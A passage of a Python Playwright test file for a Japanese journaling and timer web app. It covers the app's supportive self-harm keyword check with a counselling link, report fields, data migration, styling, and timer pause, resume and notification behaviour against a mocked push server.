        self.assertNotIn("heavy", stored(page))

        page = write()
        page.wait_for_function("t => document.getElementById('report-reply-line').textContent === t", arg=ask)
        self.assertEqual(state(page), [True, True, True])
        self.assertEqual(page.eval_on_selector_all("#report-ask button", "els => els.map(e => e.textContent)"), ["そういう気持ちがある", "言葉のあや"])
        self.assertEqual(page.get_attribute("#report-help", "href"), "https://www.mhlw.go.jp/mamorouyokokoro/")
        self.assertEqual(page.text_content("#report-help"), "相談できる所厚生労働省「まもろうよ こころ」")
        self.assertEqual((stored(page)["heavy"]["words"], stored(page)["heavy"]["answer"]), (["消えたい"], None))
        small = page.evaluate("getComputedStyle(document.querySelector('#report-help .help-name')).fontSize")
        page.click("#report-ask-yes")
        self.assertEqual(page.text_content("#report-reply-line"), "書いてくれてよかった。軽くは受け取らない。……俺は、そこへは行けない。誰か一人でいい、話せる相手を頼ってくれ。")
        self.assertEqual((state(page), stored(page)["heavy"]["answer"]), ([True, False, True], "yes"))
        big = page.evaluate("getComputedStyle(document.querySelector('#report-help .help-name')).fontSize")
        self.assertGreater(float(big[:-2]), float(small[:-2]))  # はっきり見せる
        page.click("#report-save")  # 保存し直しても、重ねて聞かない。「悪くない日だった」のような、いつもの返事も出さない
        self.assertEqual(state(page), [True, False, True])
        self.assertIn("書いてくれてよかった", page.text_content("#report-reply-line"))

        page = write()
        page.click("#report-ask-no")
        self.assertEqual((page.text_content("#report-reply-line"), state(page), stored(page)["heavy"]["answer"]), ("そうか。", [True, False, False], "no"))
        page.click("#report-save")
        page.wait_for_function("document.getElementById('report-reply-line').textContent.startsWith('記録した')")  # 「言葉のあや」の日は、ふつうの日

        page = write()  # 答えずに離れた：重ねて聞かない。「相談できる所」は残す
        page.evaluate("location.hash = '#home'")
        page.wait_for_selector("#view-home", state="visible")
        page.evaluate("location.hash = '#report'")
        page.wait_for_selector("#view-report", state="visible")
        self.assertEqual(state(page), [False, False, True])
        page.click("#report-save")
        self.assertEqual(state(page), [False, False, True])
        page.reload()
        page.wait_for_selector("#view-report", state="visible")
        page.wait_for_function("dialogue !== null")
        self.assertEqual((state(page), stored(page)["heavy"]["answer"]), ([False, False, True], None))
        page.fill("#report-feel", "恥ずかしかった")  # 書き直して言葉がなくなったら、案内も消える
        page.click("#report-save")
        page.wait_for_selector("#report-reply", state="visible")
        self.assertEqual(state(page), [True, False, False])

        for word in ("死にたい", "消えたい", "いなくなりたい", "自殺", "死のう", "生きていたくない"):  # 調べる言葉は6つ。どの欄に書いても見る
            self.assertEqual(page.evaluate("w => ['feel', 'log', 'memo'].map((k) => Report.heavyOf({ [k]: 'もう' + w + '。' }).words[0])", word), [word] * 3)
        self.assertIsNone(page.evaluate("Report.heavyOf({ feel: 'つらい', log: '電気を消した' })"))
        page = write(size=(320, 640))  # 細い画面でも、はみ出さない
        self.assertLessEqual(page.evaluate("document.documentElement.scrollWidth"), 320)
        for sel in ("#report-ask-yes", "#report-ask-no", "#report-help"):
            self.assertGreaterEqual(page.locator(sel).bounding_box()["height"], 44, sel)

    def test_no_ahau_on_the_day_asked(self):
        """つらい言葉について聞いた日は、アハウの合いの手を出さない（D-260）。次の日からは出す"""
        line = "dialogue.report_saved.conditions[0].lines = ['……。／ アハウ：やれやれ']; showLine('report_saved.good')"
        asked = {"mood": "tired", "feel": "消えたい", "savedAt": 1, "heavy": {"words": ["消えたい"], "answer": "no", "at": 1}}
        for key, shown in (("2026-11-09", False), ("2026-11-08", True)):
            page = self.clock_page(21, 0, "#home", day=9, init_script="localStorage.setItem('db.reports', %s)" % json.dumps(json.dumps({key: asked})))
            page.evaluate(line)
            self.assertEqual((page.text_content("#bubble-text"), page.is_visible("#ahau-line")), ("……。", shown), key)

    def test_report_keeps_old_fields(self):
        """なくした欄（「気になったこと」D-240・「知っておいてほしいこと」D-244）。前に書いた分・書きかけは消さず、これまでの日報に元の名前で出す"""
        reports = {"2026-11-08": {"mood": "normal", "concern": "案内文の長さ", "know": "今週は当番", "savedAt": 1}, "2026-11-09": {"mood": "normal", "concern": "朝の分", "know": "薬で眠い", "savedAt": 2}}
        page = self.report_page(reports=reports)
        page.fill("#report-log", "資料")
        page.click("#report-save")
        stored = json.loads(page.evaluate("localStorage.getItem('db.reports')"))
        self.assertEqual([stored["2026-11-09"][k] for k in ("log", "concern", "know")], ["資料", "朝の分", "薬で眠い"])
        for text in ("気になったこと", "案内文の長さ", "知っておいてほしいこと", "今週は当番"):
            self.assertIn(text, page.text_content("#report-list"))
        page = self.report_page()
        page.evaluate("localStorage.setItem('db.reportDraft', JSON.stringify({ date: '2026-11-09', mood: null, log: '途中', concern: '前の版の書きかけ', know: '前の欄の書きかけ', memo: '' }))")
        page.reload()
        page.wait_for_selector("#view-report", state="visible")
        page.click("#report-save")
        stored = json.loads(page.evaluate("localStorage.getItem('db.reports')"))["2026-11-09"]
        self.assertEqual((stored["log"], stored["concern"], stored["know"]), ("途中", "前の版の書きかけ", "前の欄の書きかけ"))

    def test_report_feel_field(self):
        """気分（D-259）：調子とできごとの間の1行の欄。どれも任意なので、これだけでも保存できる。書きかけも残る。キーボードの「次へ」では保存せず、できごとへ移る"""
        page = self.report_page()
        top = lambda sel: page.eval_on_selector(sel, "e => e.getBoundingClientRect().top")
        self.assertEqual(sorted(["#report-form .mood", "#report-feel", "#report-log", "#report-memo", "#report-save"], key=top), ["#report-form .mood", "#report-feel", "#report-log", "#report-memo", "#report-save"])
        self.assertEqual(page.eval_on_selector("#report-feel", "e => [e.tagName, e.type, e.maxLength, e.placeholder]"), ["INPUT", "text", 200, ""])
        self.assertEqual(page.locator("#report-topic, #report-topic-field").count(), 0)  # 今週の話題の欄はない
        page.fill("#report-feel", "少し緊張した")
        page.press("#report-feel", "Enter")
        self.assertEqual((page.evaluate("document.activeElement.id"), page.evaluate("localStorage.getItem('db.reports')")), ("report-log", None))
        page.reload()
        page.wait_for_selector("#view-report", state="visible")
        self.assertEqual(page.input_value("#report-feel"), "少し緊張した")  # 書きかけ
        page.click("#report-save")
        self.assertEqual(page.text_content("#report-status"), "保存済み（21:00）")
        stored = json.loads(page.evaluate("localStorage.getItem('db.reports')"))["2026-11-09"]
        self.assertEqual((stored["feel"], stored["log"], stored["memo"], stored["mood"]), ("少し緊張した", "", "", None))
        # これまでの日報：気分 → できごと → 明日へのメモ。前の版の日報（気分なし）はそのまま
        page = self.report_page(day=10, reports={"2026-11-09": {"mood": "good", "feel": "楽しい", "log": "映画", "memo": "洗濯", "savedAt": 1}, "2026-11-08": {"mood": "good", "log": "前の版", "savedAt": 1}})
        self.assertEqual(page.eval_on_selector_all("#report-list li", "els => els.map((e) => [...e.querySelectorAll('dt, dd')].map((x) => x.textContent))"),
                         [["気分", "楽しい", "できごと", "映画", "明日へのメモ", "洗濯"], ["できごと", "前の版"]])

    def test_topic_written_before_is_kept(self):
        """今週の話題（D-244）の欄はなくした（D-259）。前に書いた分は消さない。送るものの説明には、まだ送るかもしれない間だけ「今週の話題」を残す"""
        page = self.report_page()
        shown = lambda p: p.eval_on_selector_all(".topic-written", "els => els.map((e) => !e.hidden)")
        self.assertEqual(set(shown(page)), {False})
        put = "localStorage.setItem('db.topic', JSON.stringify({ '2026-11-09': { text: '発表のこと', at: 1 } }));"
        for day, want in ((15, True), (22, True), (23, False)):  # その週・次の週（週報は「先週」の分）・2週あと
            p = self.clock_page(21, 0, "#report", day=day, init_script=put)
            p.wait_for_selector("#view-report", state="visible", timeout=3_000)
            self.assertEqual(set(shown(p)), {want}, day)
            p.fill("#report-log", "a")
            p.click("#report-save")
            self.assertEqual(json.loads(p.evaluate("localStorage.getItem('db.topic')"))["2026-11-09"]["text"], "発表のこと")

    def test_report_says_the_day_only_once(self):
        """どの日の日報かは、見出しの右の日付だけ（D-218）。欄の名前に「今日の」を付けない。小さい画面でも見出しと重ならない"""
        page = self.report_page(size=(320, 568))
        self.assertEqual(page.eval_on_selector_all("#report-form .form-label, #report-form label", "els => els.map((e) => e.textContent)"), ["調子", "気分", "できごと", "明日へのメモ"])
        self.assertEqual(page.eval_on_selector("#view-report h1", "e => e.innerText.replace(/\\s+/g, ' ')"), "REPORT 日報 11月9日(月)")
        box = page.evaluate("""() => { const h = document.querySelector('#view-report h1'), d = document.getElementById('report-date').getBoundingClientRect(), r = document.createRange();
          r.selectNode([...h.childNodes].find((n) => n.nodeType === 3 && n.textContent.trim())); const t = r.getBoundingClientRect(), H = h.getBoundingClientRect();
          return { gap: d.left - t.right, right: Math.abs(d.right - H.right), inside: d.top >= H.top && d.bottom <= H.bottom, low: Math.abs(d.bottom - t.bottom) }; }""")
        self.assertGreater(box["gap"], 8)
        self.assertLess(box["right"], 1)
        self.assertTrue(box["inside"])
        self.assertLess(box["low"], 6)

    def test_report_empty_is_not_saved(self):
        page = self.report_page()
        page.click("#report-save")
        self.assertIn("1つの欄", page.text_content("#report-status"))
        self.assertIsNone(page.evaluate("localStorage.getItem('db.reports')"))

    def test_report_before_4am_counts_as_previous_day(self):
        page = self.report_page(hour=1, minute=30, day=10)
        self.assertEqual(page.text_content("#report-date"), "11月9日(月)")
        page.fill("#report-log", "夜ふかし")
        page.click("#report-save")
        self.assertIn("2026-11-09", json.loads(page.evaluate("localStorage.getItem('db.reports')")))

    def test_report_history_newest_first_and_excludes_today(self):
        reports = {
            "2026-11-07": {"mood": "good", "done": "七日", "savedAt": 1},
            "2026-11-08": {"mood": "normal", "done": "八日", "left": "残り", "savedAt": 2},
            "2026-11-09": {"mood": "tired", "done": "今日", "savedAt": 3},
        }
        page = self.report_page(reports=reports)
        dates = page.eval_on_selector_all("#report-list .report-item-date", "els => els.map(e => e.textContent)")
        self.assertEqual(dates, ["11月8日(日)", "11月7日(土)"])
        self.assertEqual(page.input_value("#report-log"), "今日")
        page.click("#report-list li:first-child summary")
        self.assertIn("残り", page.text_content("#report-list li:first-child dl"))

    def test_report_history_shows_seven_days_then_more(self):
        reports = {f"2026-10-{d:02d}": {"mood": "normal", "done": f"{d}日", "savedAt": d} for d in range(10, 26)}  # 16日分
        page = self.report_page(reports=reports)
        self.assertEqual(len(page.query_selector_all("#report-list li")), 7)
        self.assertEqual(page.text_content("#report-list li:first-child .report-item-date"), "10月25日(日)")
        self.assertEqual(page.text_content("#report-more"), "もっと見る（残り9日分）")
        page.click("#report-more")
        self.assertEqual(len(page.query_selector_all("#report-list li")), 14)
        page.click("#report-more")
        self.assertEqual(len(page.query_selector_all("#report-list li")), 16)
        self.assertTrue(page.is_hidden("#report-more"))
        self.assertEqual(len(json.loads(page.evaluate("localStorage.getItem('db.reports')"))), 16)  # データは消さない

    def test_report_selected_mood_is_gold_outline_with_check(self):
        page = self.report_page()
        sel = "#report-form .mood[data-mood=good]"
        self.assertTrue(page.is_hidden(sel + " .mood-check"))
        page.click(sel)
        self.assertTrue(page.is_visible(sel + " .mood-check"))
        style = page.eval_on_selector(sel, """e => [getComputedStyle(e).color, getComputedStyle(e).backgroundColor,
          getComputedStyle(e, '::before').backgroundColor]""")
        self.assertEqual(style[:2], ["rgb(232, 196, 92)", "rgb(232, 196, 92)"])  # 金の文字・金の縁
        self.assertNotEqual(style[2], "rgb(232, 196, 92)")  # 中は金で塗らない（金の塗りは「保存する」だけ）
        other = page.eval_on_selector("#report-form .mood[data-mood=tired]", "e => getComputedStyle(e).color")
        self.assertNotEqual(other, "rgb(232, 196, 92)")
        self.assertLessEqual(page.evaluate("document.documentElement.scrollWidth"), 393)

    def test_report_screen_one_gold_fill_and_inputs(self):
        page = self.report_page(size=(375, 667))
        fills = page.evaluate("""() => [...document.querySelectorAll('#view-report *')]
          .filter((e) => e.getClientRects().length && getComputedStyle(e).backgroundColor === 'rgb(232, 196, 92)')
          .map((e) => e.id || e.className)""")
        self.assertEqual(fills, ["report-save"])
        sizes = page.eval_on_selector_all("#view-report input, #view-report textarea", "els => els.map(e => parseFloat(getComputedStyle(e).fontSize))")
        self.assertTrue(all(sz >= 16 for sz in sizes), sizes)
        self.assertLessEqual(page.evaluate("document.documentElement.scrollWidth"), 375)
        page.wait_for_function("document.getElementById('report-history-empty').textContent.startsWith('キィニチ')", timeout=3_000)


    # ---------- タイマー画面（D-026 ③, D-028） ----------
    WORKER = "https://kiinichi-push-v2.numwm.workers.dev"  # 招待制の送信サーバー（D-173。前の送信サーバーは段 8 でやめた。D-185）
    GOLD_FILLS = """() => [...document.querySelectorAll('#view-timer *, #timer-sheet *, #pomo-sheet *')]
      .filter((e) => e.getClientRects().length && getComputedStyle(e).backgroundColor === 'rgb(232, 196, 92)')
      .map((e) => e.id || e.className)"""

    def timer_page(self, hour=10, minute=0, day=9, state=None, size=(393, 852)):
        """端末の鍵なし（送信サーバーは呼ばれない）でタイマー画面を開く。"""
        init = None
        if state is not None:
            init = "localStorage.setItem('db.timer', %s)" % json.dumps(json.dumps(state))
        page = self.clock_page(hour, minute, "#timer", day=day, init_script=init, size=size)
        page.wait_for_selector("#view-timer", state="visible", timeout=3_000)
        return page

    def fake_timer_worker(self, calls, status=200, body='{"ok":true}'):
        def handler(route):
            req = route.request
            cors = {"Access-Control-Allow-Origin": "*", "Access-Control-Allow-Headers": "Authorization, Content-Type",
                    "Access-Control-Allow-Methods": "GET, POST, OPTIONS"}
            if req.method == "OPTIONS":
                route.fulfill(status=204, headers=cors)
                return
            if req.method == "GET":  # 起動時の購読の確認（/api/status）。予約・取り消しの呼び出しには数えない
                route.fulfill(status=200, content_type="application/json", headers=cors, body='{"subscribed":true,"queue":[]}')
                return
            calls.append(req)
            route.fulfill(status=status, content_type="application/json", headers=cors, body=body)
        return handler

    def routed_timer_page(self, calls, status=200, body='{"ok":true}', **kw):
        """送信サーバーを偽物にしてからタイマー画面を開く（読み込み時の呼び出しも受けられるよう、開く前に差し替える）。"""
        init = "localStorage.setItem('push.device', JSON.stringify({ id: 'tok', secret: '123' }));" if kw.get("device", True) else ""  # 招待で登録済みの端末（Bearer tok.123）
        if not kw.get("voice"):  # タイマーの呼び出しだけを数えるため、声掛けの予約（D-049）は止める
            init += "if (!localStorage.getItem('db.prefs')) localStorage.setItem('db.prefs', JSON.stringify({ voice: false }));"
        if kw.get("state") is not None:
            init += "localStorage.setItem('db.timer', %s);" % json.dumps(json.dumps(kw["state"]))
        ctx = self.browser.new_context(permissions=["notifications"], viewport={"width": 393, "height": 852})
        self.addCleanup(ctx.close)
        ctx.add_init_script(READY)
        ctx.add_init_script(VISIBILITY)
        ctx.add_init_script(init)
        if kw.get("fake_push"):
            ctx.add_init_script(FAKE_PUSH)
        ctx.route(self.WORKER + "/**", kw.get("handler") or self.fake_timer_worker(calls, status, body))
        page = ctx.new_page()
        errors = []
        page.on("pageerror", lambda e: errors.append(str(e)))
        self.addCleanup(lambda: self.assertEqual(errors, [], "JSエラーが出ている"))
        page.clock.install(time=datetime(2026, 11, 9, kw.get("hour", 10), kw.get("minute", 0), 0))
        page.goto(self.base + "index.html?mode=standalone#timer")
        page.wait_for_function("dialogue !== null", timeout=3_000)
        return page

    def wait_calls(self, page, calls, n):
        deadline = 50
        while len(calls) < n and deadline:
            page.wait_for_timeout(100)
            deadline -= 1
        self.assertGreaterEqual(len(calls), n)

    def one_off_timer(self, page, minutes, name=""):
        """一覧に残さず、今回だけのタイマーを始める（D-206）"""
        page.click("#timer-new-open")
        page.click("#timer-keep")
        page.fill("#timer-new-name", name)
        page.fill("#timer-new-min", str(minutes))
        page.click("#timer-new-save")

    def quit_timer(self, page):
        """終了：一時停止してから押す（D-208）。止めた直後の0.5秒は、二度押しで終わらないよう受け付けない"""
        if page.is_hidden("#timer-stop"):
            page.click("#timer-pause")
        page.clock.run_for(600)
        page.click("#timer-stop")
        page.wait_for_selector("#timer-idle", state="visible", timeout=3_000)

    def timer_rows(self, page):
        return page.eval_on_selector_all("#timer-list li", "els => els.map(e => e.textContent)")

    def timer_state(self, page):
        return json.loads(page.evaluate("localStorage.getItem('db.timer')"))

    def test_timer_lists_first_timers(self):
        page = self.timer_page()
        self.assertEqual(self.timer_rows(page), ["作業25分", "休憩5分", "入浴20分", "歯磨き3分"])
        self.assertEqual(page.eval_on_selector_all("#timer-list li button", "els => els.map(e => e.getAttribute('aria-label'))")[:2], ["「作業」25分を開始", "「作業」を編集"])
        self.assertEqual(len(page.query_selector_all("#timer-list li button")), 8)  # 1行に「開始」と「編集」の2つだけ
        self.assertTrue(page.is_hidden("#timer-empty"))
        self.assertTrue(page.is_hidden("#timer-running"))
        self.assertTrue(page.is_hidden("#timer-done"))

    def test_timer_start_counts_down_and_survives_reload(self):
        page = self.timer_page()
        page.click("#timer-list li[data-id=work] .task-main")
        self.assertTrue(page.is_visible("#timer-running"))
        self.assertTrue(page.is_hidden("#timer-idle"))
        self.assertEqual(page.text_content("#timer-name"), "作業")
        self.assertEqual(page.text_content("#timer-rest"), "25:00")
        self.assertEqual(page.text_content("#timer-end"), "10:25 に終わる")
        page.clock.run_for(61_000)
        self.assertEqual(page.text_content("#timer-rest"), "23:59")
        end_at = self.timer_state(page)["running"]["endAt"]
        page.reload()  # 終了時刻を保存しているので、開き直しても残り時間は正しい
        page.wait_for_selector("#timer-running", state="visible")
        self.assertEqual(self.timer_state(page)["running"]["endAt"], end_at)
        self.assertRegex(page.text_content("#timer-rest"), r"^23:5\d$")

    def test_timer_finishes_with_character_line_and_close(self):
        page = self.timer_page()
        page.click("#timer-list li[data-id=brush] .task-main")
        page.clock.run_for(3 * 60_000 + 500)
        self.assertTrue(page.is_visible("#timer-done"))
        self.assertTrue(page.is_hidden("#timer-running"))
        self.assertEqual([page.text_content("#timer-done-title"), page.text_content(".timer-over"), page.text_content("#timer-done-at")], ["歯磨き", "終了", "10:03"])
        self.assertEqual(page.text_content("#timer-done-line"), "時間だ。口をゆすげ。")
        page.click("#timer-close")
        self.assertTrue(page.is_visible("#timer-idle"))
        self.assertIsNone(self.timer_state(page)["done"])

    def test_timer_finished_while_closed_shows_done_on_open(self):
        # 10:00 に開く。9:57 に終わっていたタイマーは「終了」として出る
        end = int(datetime(2026, 11, 9, 9, 57, 0).timestamp() * 1000)
        state = {"custom": [], "running": {"name": "入浴", "minutes": 20, "kind": "bath", "endAt": end,
                                           "line": 0, "text": "上がる時間だ。のぼせる前に出ろ。水分、忘れるな。", "notify": "ok"}}
        page = self.timer_page(state=state)
        self.assertTrue(page.is_visible("#timer-done"))
        self.assertEqual([page.text_content("#timer-done-title"), page.text_content("#timer-done-at")], ["入浴", "09:57"])

    def test_timer_one_off_is_not_added_to_list(self):
        """「「登録したタイマー」に入れる」をオフにすると、一覧に足さずにその場で始まる。名前は任意（D-206）"""
        page = self.timer_page()
        page.click("#timer-new-open")
        self.assertEqual([page.get_attribute("#timer-keep", "aria-checked"), page.text_content("#timer-new-save")], ["true", "保存"])  # はじめはオン
        self.assertTrue(page.is_hidden("#timer-name-aside"))
        page.click("#timer-keep")
        self.assertEqual([page.get_attribute("#timer-keep", "aria-checked"), page.text_content("#timer-new-save")], ["false", "開始"])
        self.assertTrue(page.is_visible("#timer-name-aside"))
        self.assertIn("一覧には入れず", page.text_content("#timer-keep-hint"))
        self.assertEqual(page.evaluate(self.GOLD_FILLS), ["timer-new-save"])
        page.click("#timer-new-save")
        self.assertIn("1〜600分", page.text_content("#timer-form-status"))
        for bad in ("0", "601", "2.5"):
            page.fill("#timer-new-min", bad)
            page.click("#timer-new-save")
            self.assertTrue(page.is_visible("#timer-form"), bad)
        page.fill("#timer-new-min", "90")
        page.click("#timer-new-save")
        self.assertTrue(page.is_hidden("#timer-form"))
        self.assertEqual(page.text_content("#timer-name"), "90分")  # 名前がなければ、長さが名前になる
        self.assertEqual(page.text_content("#timer-rest"), "1:30:00")
        self.assertEqual([t["name"] for t in self.timer_state(page)["list"]], ["作業", "休憩", "入浴", "歯磨き"])
        self.quit_timer(page)
        self.assertIsNone(self.timer_state(page)["running"])
        self.assertEqual(len(self.timer_rows(page)), 4)
        self.one_off_timer(page, 7, "電話")
        self.assertEqual(page.text_content("#timer-name"), "電話")
        self.quit_timer(page)
        # 次に開いたときは、またオンから
        page.click("#timer-new-open")
        self.assertEqual([page.get_attribute("#timer-keep", "aria-checked"), page.input_value("#timer-new-name")], ["true", ""])

    def test_timer_create_persist_start_delete_undo(self):
        page = self.timer_page()
        page.click("#timer-new-open")
        self.assertTrue(page.is_hidden("#timer-delete"))
        page.click("#timer-new-save")
        self.assertIn("名前", page.text_content("#timer-form-status"))
        page.fill("#timer-new-name", "ストレッチ")
        page.click("#timer-new-save")
        self.assertIn("1〜600分", page.text_content("#timer-form-status"))
        page.fill("#timer-new-min", "10")
        page.click("#timer-new-save")
        self.assertTrue(page.is_hidden("#timer-form"))
        self.assertTrue(page.is_visible("#timer-idle"))  # 保存しただけでは始まらない
        self.assertEqual(self.timer_rows(page)[-1], "ストレッチ10分")
        page.reload()
        page.wait_for_selector("#view-timer", state="visible")
        self.assertEqual(len(self.timer_rows(page)), 5)
        page.click("#timer-list li:last-child .task-main")
        self.assertEqual(page.text_content("#timer-name"), "ストレッチ")
        self.quit_timer(page)
        # 削除は編集の画面の中。確かめてから消し、5秒は取り消せる
        page.click("#timer-list li:last-child .timer-edit")
        page.click("#timer-delete")
        self.assertEqual(page.text_content("#confirm-text"), "「ストレッチ」を削除しますか？")
        page.keyboard.press("Escape")  # Esc は「やめる」と同じ
        self.assertEqual(len(self.timer_rows(page)), 5)
        self.assertTrue(page.is_visible("#timer-form"))  # 編集の画面に戻るだけ
        page.click("#timer-delete")
        page.click("#confirm-ok")
        page.wait_for_selector("#timer-toast", state="visible", timeout=3_000)  # 確認の結果は非同期で届く
        self.assertTrue(page.is_hidden("#timer-form"))
        self.assertEqual(len(self.timer_rows(page)), 4)
        self.assertIn("削除しました", page.text_content("#timer-toast"))
        page.click("#timer-toast .undo")
        self.assertEqual(self.timer_rows(page)[-1], "ストレッチ10分")
        page.click("#timer-list li:last-child .timer-edit")
        page.click("#timer-delete")
        page.click("#confirm-ok")
        page.wait_for_selector("#timer-toast", state="visible", timeout=3_000)
        page.clock.run_for(5_100)
        self.assertTrue(page.is_hidden("#timer-toast"))
        self.assertEqual([t["id"] for t in self.timer_state(page)["list"]], ["work", "break", "bath", "brush"])

    def test_timer_first_timers_can_be_deleted_and_stay_deleted(self):
        """初めから入っているタイマーも消せて、開き直しても戻らない。全部消しても使える（D-206）"""
        page = self.timer_page()
        for left in (3, 2, 1, 0):
            page.click("#timer-list li:first-child .timer-edit")
            page.click("#timer-delete")
            page.click("#confirm-ok")
            page.wait_for_function("(n) => document.querySelectorAll('#timer-list li').length === n", arg=left, timeout=3_000)
            if left == 3:
                page.reload()
                page.wait_for_function("dialogue !== null")
                self.assertEqual(self.timer_rows(page), ["休憩5分", "入浴20分", "歯磨き3分"])
                self.assertEqual(page.evaluate("Timer.workMinutes()"), 25)  # 「作業」がなくても、タスクからは25分で始められる
        page.reload()
        page.wait_for_function("dialogue !== null")
        self.assertEqual(self.timer_rows(page), [])
        self.assertTrue(page.is_visible("#timer-empty"))
        self.assertEqual(self.timer_state(page)["list"], [])
        self.assertTrue(page.is_visible("#pomo-start"))  # ポモドーロの場所は変わらない
        page.click("#timer-new-open")
        page.fill("#timer-new-name", "読書")
        page.fill("#timer-new-min", "15")
        page.click("#timer-new-save")
        self.assertEqual(self.timer_rows(page), ["読書15分"])
        self.assertTrue(page.is_hidden("#timer-empty"))

    def test_timer_list_carried_over_from_schema5(self):
        """前の形（custom・builtin）を、1つの一覧に引き継ぐ。動いているタイマーと、変えてあった時間もそのまま（D-206。版 5 → 6）"""
        end = int(datetime(2026, 11, 9, 10, 10, 0).timestamp() * 1000)
        old = {"custom": [{"id": "x", "name": "読書", "minutes": 15}], "builtin": {"work": 50}, "done": None, "cancelPending": False,
               "running": {"name": "読書", "minutes": 15, "kind": "default", "endAt": end, "startedAt": end - 900_000, "line": 0, "text": "時間だ。", "notify": "ok"}}
        init = ("if (!localStorage.getItem('db.meta')) { localStorage.setItem('db.meta', JSON.stringify({ schema: 5 }));"
                "localStorage.setItem('db.timer', %s); }" % json.dumps(json.dumps(old)))
        page = self.clock_page(10, 0, "#timer", init_script=init)
        self.assertEqual(page.text_content("#timer-name"), "読書")
        self.assertRegex(page.text_content("#timer-rest"), r"^(10:00|09:5\d)$")
        st = self.timer_state(page)
        self.assertEqual(st["list"], [{"id": "work", "name": "作業", "minutes": 50}, {"id": "break", "name": "休憩", "minutes": 5}, {"id": "bath", "name": "入浴", "minutes": 20},
                                      {"id": "brush", "name": "歯磨き", "minutes": 3}, {"id": "x", "name": "読書", "minutes": 15}])
        self.assertEqual([k for k in ("custom", "builtin") if k in st], [])
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.meta')"))["schema"], 7)
        self.assertEqual(page.evaluate("Timer.rows()"), [["作業", 50, "用途別（初めは25分）"], ["休憩", 5, "用途別"], ["入浴", 20, "用途別"], ["歯磨き", 3, "用途別"], ["読書", 15, "自分で作った"]])

    def test_timer_shows_only_what_is_needed_while_running(self):
        """動いている間に出すのは、名前・残り時間・通知の時刻・一時停止だけ。止まったら「終了」と「再開」（D-208）"""
        seen = """() => [...document.querySelectorAll('#timer-running *')].filter((e) => !e.children.length && e.textContent.trim() && e.offsetParent).map((e) => e.textContent.trim())"""
        buttons = """() => [...document.querySelectorAll('#timer-running button')].filter((e) => e.offsetParent).map((e) => e.textContent.trim())"""
        page = self.routed_timer_page([])
        for start in ("#timer-list li[data-id=work] .task-main", "#pomo-start"):
            page.click(start)
            page.wait_for_selector("#timer-when.is-ok", timeout=3_000)
            page.clock.run_for(60_000)
            shown = page.evaluate(seen)
            self.assertRegex("|".join(shown), r"^作業\|2[34]:\d\d\|10:2\d に通知\|一時停止$", start)
            self.assertEqual(page.evaluate(buttons), ["一時停止"])
            self.assertEqual(page.is_visible("#pomo-cycle"), start == "#pomo-start")  # 回数の印は、ポモドーロだけ
            page.click("#timer-pause")
            self.assertEqual(page.evaluate(buttons), ["終了", "再開"])
            self.assertEqual(page.text_content("#timer-end"), "一時停止中")
            self.quit_timer(page)

    def test_timer_double_tap_on_pause_does_not_quit(self):
        """「一時停止」を続けて押しても、同じ場所に出た「終了」では終わらない（D-208）"""
        page = self.timer_page()
        for start, state in (("#timer-list li[data-id=work] .task-main", self.timer_state), ("#pomo-start", self.pomo_state)):
            page.click(start)
            page.evaluate("document.getElementById('timer-pause').click(); document.getElementById('timer-stop').click()")
            self.assertTrue(page.is_visible("#timer-running"), start)
            self.assertIsNotNone(state(page)["running" if start.startswith("#timer") else "run"])
            self.quit_timer(page)

    def test_timer_break_shows_break_line(self):
        """休憩のタイマーは、休憩のセリフを出す（D-208）"""
        page = self.timer_page()
        page.click("#timer-list li[data-id=break] .task-main")
        self.assertEqual(self.visible_says(page, "timer"), ["今は休め。時間は俺が見てる。"])
        page.click("#timer-pause")
        self.assertEqual(self.visible_says(page, "timer"), ["止めておく。残りはそのままだ。"])

    def test_timer_pause_resume_and_quit(self):
        """一時停止：残りが減らず、終わりの時刻を過ぎても終わらない。開き直しても止まったまま。再開：続きから。終了：止めてから（D-206・D-208）"""
        calls = []
        page = self.routed_timer_page(calls)
        page.click("#timer-list li[data-id=work] .task-main")
        self.wait_calls(page, calls, 1)
        page.wait_for_selector("#timer-when.is-ok", timeout=3_000)
        page.clock.run_for(5 * 60_000)
        self.assertEqual([page.text_content("#timer-pause-text"), page.text_content("#timer-rest"), page.is_visible("#timer-stop")], ["一時停止", "20:00", False])
        page.click("#timer-pause")
        self.wait_calls(page, calls, 2)
        self.assertEqual([calls[1].url.rsplit("/", 1)[1], json.loads(calls[1].post_data)], ["cancel", {"key": "timer"}])  # 止めている間に通知が届かない
        self.assertEqual([page.text_content("#timer-pause-text"), page.text_content("#timer-end"), page.is_visible("#timer-when svg"), page.is_visible("#timer-stop")], ["再開", "一時停止中", False, True])
        self.assertEqual(page.evaluate(self.GOLD_FILLS), ["timer-pause"])  # 次に押すのは「再開」
        self.assertEqual(self.visible_says(page, "timer"), ["止めておく。残りはそのままだ。"])
        page.clock.run_for(40 * 60_000)  # 終わるはずだった時刻を過ぎる
        self.assertEqual(page.text_content("#timer-rest"), "20:00")
        page.reload()
        page.wait_for_function("dialogue !== null")
        page.wait_for_timeout(300)
        self.assertEqual([page.text_content("#timer-rest"), page.text_content("#timer-end")], ["20:00", "一時停止中"])
        self.assertEqual(len(calls), 2)  # 開き直しただけでは予約しない
        self.assertEqual(page.evaluate("Timer.runningName()"), "作業")
        page.click("#timer-pause")
        self.wait_calls(page, calls, 3)
        body = json.loads(calls[2].post_data)
        run = self.timer_state(page)["running"]
        self.assertEqual([calls[2].url.rsplit("/", 1)[1], body["at"], "pausedLeft" in run], ["schedule", run["endAt"], False])
        self.assertAlmostEqual(run["endAt"] - page.evaluate("Date.now()"), 20 * 60_000, delta=2_000)  # 続きから
        page.clock.run_for(60_000)
        self.assertRegex(page.text_content("#timer-rest"), r"^(19:00|18:5\d)$")
        self.quit_timer(page)
        self.wait_calls(page, calls, 4)
        self.assertTrue(calls[3].url.endswith("/api/cancel"))
        self.assertIsNone(self.timer_state(page)["running"])

    def test_timer_finishes_after_resume(self):
        """再開したあとは、止めていた分だけ遅れて終わる"""
        page = self.timer_page()
        page.click("#timer-list li[data-id=brush] .task-main")
        page.clock.run_for(60_000)
        page.click("#timer-pause")
        page.clock.run_for(10 * 60_000)
        page.click("#timer-pause")
        page.clock.run_for(119_000)
        self.assertTrue(page.is_visible("#timer-running"))
        page.clock.run_for(1_500)
        self.assertTrue(page.is_visible("#timer-done"))
        self.assertEqual(page.text_content("#timer-done-at"), "10:13")

    def test_timer_reserves_notification_and_cancels_on_stop(self):
        calls = []
        page = self.routed_timer_page(calls)
        page.click("#timer-list li[data-id=work] .task-main")
